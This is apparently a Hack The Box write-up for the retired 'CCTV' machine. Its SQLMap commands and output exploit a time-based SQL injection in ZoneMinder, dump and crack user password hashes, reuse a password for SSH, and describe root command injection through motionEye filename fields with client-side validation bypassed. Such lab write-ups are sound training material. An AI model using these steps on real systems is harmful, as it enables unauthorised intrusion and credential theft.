---
title: "HTB CCTV - Writeup"
date: 2026-12-02
summary: "ZoneMinder SQL injection, password reuse and command injection in a root-run motionEye service."
category: "Hack The Box"
os: "Linux"
difficulty: "Easy"
tags: ["SQL Injection", "ZoneMinder", "motionEye", "Password Reuse", "Command Injection"]
status: "retired"
draft: false
---

![CCTV machine icon](../../images/cctv/machine-icon.png)

## Enumeration

The Nmap scan identified two open services: SSH and HTTP. I added `cctv.htb` to `/etc/hosts` and started enumerating directories on the web server. This led me to `/zm`, which hosted a ZoneMinder instance. The application accepted the default administrator credentials.

## Initial access through ZoneMinder

ZoneMinder was running version 1.37.63. I found a time-based blind SQL injection in the event request handler and tested the `tid` GET parameter with SQLMap using my authenticated session.

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --cookie="ZMSESSID=<redacted>"
```

```text
[16:37:54] [INFO] resuming back-end DBMS 'mysql'
[16:37:54] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: tid (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: view=request&request=event&action=removetag&tid=1 AND (SELECT 6089 FROM (SELECT(SLEEP(5)))BUGi)
---
[16:37:54] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.58
back-end DBMS: MySQL >= 5.0.12
<snip>
```

Now that I had confirmed the injection, I enumerated the current database user and the available databases.

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --cookie="ZMSESSID=<redacted>" --current-user --current-db --dbs
```

```text
<snip>
[16:39:30] [INFO] adjusting time delay to 1 second due to good response times
zmuser@localhost
current user: 'zmuser@localhost'
[16:40:58] [INFO] fetching current database
[16:40:58] [INFO] retrieved: zm
current database: 'zm'
[16:41:10] [INFO] fetching database names
[16:41:10] [INFO] fetching number of databases
[16:41:10] [INFO] retrieved: 3
<snip>
[16:51:41] [INFO] retrieved: z
[16:52:42] [ERROR] invalid character detected. retrying..
[16:52:42] [WARNING] increasing time delay to 8 seconds
m
available databases [3]:
[*] information_schema
[*] performance_schema
[*] zm
<snip>
```

The application database was `zm`. Because the injection was time-based, enumeration was slow and SQLMap had to adjust its delay several times. I limited the next step to the application database.

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --cookie="ZMSESSID=<redacted>" -D zm --tables
```

```text
Database: zm
[43 tables]
+----------------------+
<snip>
| Stats                |
| Tags                 |
| TriggersX10          |
| User_Preferences     |
| Users                |
<snip>
+----------------------+
```

The `Users` table was what I needed. I requested only the username and password columns rather than dumping the entire database.

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' --cookie="ZMSESSID=<redacted>" -D zm -T Users -C Username,Password --dump --batch --dbms=MySQL --technique=T
```

```text
<snip>
[18:43:09] [INFO] retrieved: admin
Database: zm
Table: Users
[3 entries]
+------------+--------------------------------------------------------------+
| Username   | Password                                                     |
+------------+--------------------------------------------------------------+
| superadmin | $2y$1xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |
| mark       | $2y$1xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |
| admin      | $2y$1xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |
+------------+--------------------------------------------------------------+
```

## SSH access as mark

I saved the extracted bcrypt hashes and ran John the Ripper. The command shown in the notes is reproduced as recorded.

```bash
john user_hashes.txt /usr/share/wordlists/rockyou.txt
```

```text
<snip>
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst
<redacted>       (?)
1g 0:00:01:09 7.56% 2/3 (ETA: 19:22:01) 0.01438g/s 156.3p/s 354.2c/s 354.2C/s malibu1..reynolds1
<redacted>       (?)
<snip>
```

One of the recovered passwords belonged to `mark`, and it also worked for SSH. I now had a local shell on CCTV.

## Local enumeration

I ran LinPEAS to look for potential privilege escalation paths. Two services stood out as running as root.

```text
ModemManager.service             loaded active running Modem Manager
  Potential issue in service: ModemManager.service
  â””â”€ RUNS_AS_ROOT: Service runs as root
motioneye.service                loaded active running motionEye Server
  Potential issue in service: motioneye.service
  â””â”€ RUNS_AS_ROOT: Service runs as root
```

Given the purpose of the machine, I focused on motionEye. I also found a server log under `/opt/saneo/backups` showing repeated successful operations by `sa_mark`. This suggested there was another account involved in the camera service, but I decided to investigate the root-run service first.

![Server log showing sa_mark operations](../../images/cctv/server-log.png)

The service definition confirmed its execution context.

```ini
[Unit]
Description=motionEye Server
After=network.target local-fs.target remote-fs.target

[Service]
User=root
RuntimeDirectory=motioneye
LogsDirectory=motioneye
StateDirectory=motioneye
ExecStart=/usr/local/bin/meyectl startserver -c /etc/motioneye/motioneye.conf
Restart=on-abort

[Install]
WantedBy=multi-user.target
```

The main `motioneye.conf` did not reveal much, but `motion.conf` contained the administrator username and password hash.

```text
# @admin_username admin
# @normal_username user
# @admin_password 989c5xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
# @lang en
# @enabled on
# @normal_password

setup_mode off
webcontrol_port 7999
webcontrol_interface 1
webcontrol_localhost on
webcontrol_parms 2

camera camera-1.conf
```

I forwarded the local motionEye web interface over SSH.

```bash
ssh -L 8765:127.0.0.1:8765 mark@cctv.htb
```

After logging in I recorded the following versions:

| Component | Version |
| --- | --- |
| motionEye | 0.43.1b4 |
| Motion | 4.7.1 |
| Ubuntu | 24.04 |

## Privilege escalation through motionEye

I found [GHSA-j945-qm58-4gjx](https://github.com/advisories/GHSA-j945-qm58-4gjx), which describes command injection through unsanitized Motion configuration parameters. Values from the web interface, including image and movie filename fields, can end up in camera configuration files processed by Motion. Since the service was running as root, this was the escalation path I wanted to investigate.

My notes also contain a reproduction using an interface on port 9999 with a sample RTSP camera. This is distinct from the target SSH tunnel on port 8765. I added a sample camera to access the camera-specific settings.

![motionEye Add Camera dialog](../../images/cctv/add-camera.png)

I tested the image filename field under Still Images with a harmless command that attempted to create `/tmp/test`. The browser rejected the input. I then examined the client-side validation code, particularly `makeTextValidator` and the per-element `validate()` method.

```javascript
function validate() {
    var strVal = $this.val();
    if (isValid(strVal)) {
        $this.attr('title', '');
        $this.removeClass('error');
        $this[0].invalid = false;
    }
    else {
        $this.attr('title', msg);
        $this.addClass('error');
        $this[0].invalid = true;
    }
}
```

The validation was enforced in the browser, not at the point where the server wrote the configuration. I modified the browser-side validation during the lab test, then set capture mode to interval snapshots with an interval of 10. When Motion processed the crafted filename, the command ran in the context of the root-run service and the listener received the root shell.

The original notes end at this point and do not include a terminal transcript of the final root shell or flag contents.

